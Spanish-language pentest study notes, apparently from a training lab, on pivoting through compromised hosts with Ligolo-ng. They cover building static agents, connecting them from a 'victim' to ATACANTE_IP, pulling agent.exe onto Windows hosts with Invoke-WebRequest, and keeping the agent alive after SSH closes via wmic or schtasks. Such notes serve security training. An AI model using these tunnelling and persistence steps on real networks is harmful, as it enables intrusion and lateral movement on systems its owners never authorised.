### En el atacante (proxy)

```bash
# Crear interfaz tun
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Levantar el proxy (certificado autofirmado)
sudo ./proxy -selfcert
```

### Compilar el agente para Linux (estático, evita incompatibilidad de glibc)

```bash
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -ldflags="-s -w" -o agent cmd/agent/main.go
```

- `CGO_ENABLED=0` — desactiva cgo (lo que obliga al binario a depender de la glibc del sistema donde se compila); sin cgo, Go usa su propio resolver en Go puro, resultando en un binario estático sin dependencias de libc del host destino.
- `-ldflags="-s -w"` — quita símbolos de debug/DWARF, reduce tamaño.

### Compilar el agente para Windows (mismo principio)

```bash
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -ldflags="-s -w" -o agent.exe cmd/agent/main.go
```

>[!Note]
>También existen binarios precompilados en la página de releases de GitHub, normalmente ya estáticos de fábrica.

## Uso básico (un solo pivote)

```bash
# En la víctima/pivote
./agent -connect ATACANTE_IP:11601 -ignore-cert
```

En la consola del proxy: aparece una nueva sesión → repetir `session`, `ifconfig`, `autoroute`/`start`, `ip route add` con esa sesión. El mismo patrón se repite para un tercer salto (apuntando al segundo agente en vez del primero), etc.

## Transferencia de binarios entre saltos

Servir el `agent.exe`/`agent` desde el atacante con un servidor HTTP simple:

```bash
python3 -m http.server 8000
```

Y, si el host destino no tiene ruta directa al atacante, agregar también un listener para ese puerto sobre el agente intermedio (`listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:8000 --tcp`), para poder descargarlo con:

```powershell
Invoke-WebRequest -Uri "http://IP_DEL_AGENTE_INTERMEDIO:8000/agent.exe" -OutFile agent.exe
```

## Comandos de gestión

| Comando | Uso |
|---|---|
| `listener_list` | Lista todos los listeners activos (por agente) |
| `listener_stop <ID>` | Detiene un listener específico |
| `tunnel_list` | Lista sesiones/túneles activos y su interfaz asociada |
| `interface_list` | Muestra las interfaces tun creadas y el estado de sus rutas (Active/Pending) |
| `kill` (dentro de una sesión) | Termina remotamente la sesión del agente (desde Ligolo-ng 0.8) |

## Troubleshooting

Errores reales encontrados y su solución:

1. **`GLIBC_2.34 / GLIBC_2.32 not found`** al correr el agente → el binario se compiló dinámico en un sistema con glibc más nueva que la del host destino. Solución: recompilar con `CGO_ENABLED=0` (ver sección de compilación) o usar el binario precompilado del release oficial.

2. **Ping no funciona tras hacer `autoroute`/`start`** → verificar que:
   - Se seleccionó la sesión correcta antes de correr `ifconfig`/`autoroute` (fácil confundirse de sesión en pivotes múltiples — los nombres de interfaz tipo `ens160`/`ens192` son Linux, `Ethernet0`/`Ethernet1 2` son Windows).
   - La ruta realmente quedó aplicada: `interface_list` puede reportar rutas como "Pending" aunque el `tunnel_list` diga "Online" — en ese caso, agregar la ruta manualmente: `sudo ip route add <subred>/<mascara> dev <interfaz>`.
   - Si dos interfaces tun terminan compartiendo el mismo prefijo exacto (ej. dos agentes con máscara `/16` sobre el mismo `172.16.0.0/16`), usar un prefijo más específico (`/24`) para el segmento nuevo, para que el kernel lo prefiera por longest-prefix-match sin pisar la ruta ya existente.
   - Si el ICMP sigue sin responder pero la ruta está bien, probar conectividad con TCP en vez de ping (`nmap -sT -Pn --unprivileged -p445 <IP>`) — el agente sin privilegios de administrador en Windows puede no poder forjar paquetes ICMP crudos, aunque el túnel funcione perfecto para TCP.

3. **`listen tcp 0.0.0.0:PUERTO: bind: address already in use`** al crear un `listener_add` — típicamente ocurre si la sesión del agente se reconectó (p. ej. por un blip de VPN) dejando un listener "huérfano" aún bindeado a nivel de sistema operativo en el agente, aunque `listener_list` ya no lo muestre. Solución simple: usar un puerto distinto para el nuevo listener en vez de pelear por liberar el anterior.

4. **`Invoke-WebRequest` falla con `WebCmdletIEDomNotSupportedException`** al descargar el binario en Windows → ocurre porque sin especificar destino, intenta parsear la respuesta como DOM usando el motor de Internet Explorer (no disponible en Server Core/instalaciones mínimas). Solución: siempre usar `-OutFile nombre.exe` para guardar directo a disco sin intentar parseo.

5. **El agente no sobrevive al cerrar la sesión SSH (Windows)** → Win32-OpenSSH asigna cada sesión a un Job Object; al cerrar la sesión, Windows mata todos sus procesos hijos, incluyendo cualquier proceso puesto en background con `Start-Process`/`start /B`. Para que sobreviva, lanzarlo desacoplado del Job Object vía `wmic process call create "ruta\agent.exe -connect IP:PUERTO -ignore-cert"` o una tarea programada de un solo disparo (`schtasks /create ... /sc once`).
# Skill Assessment



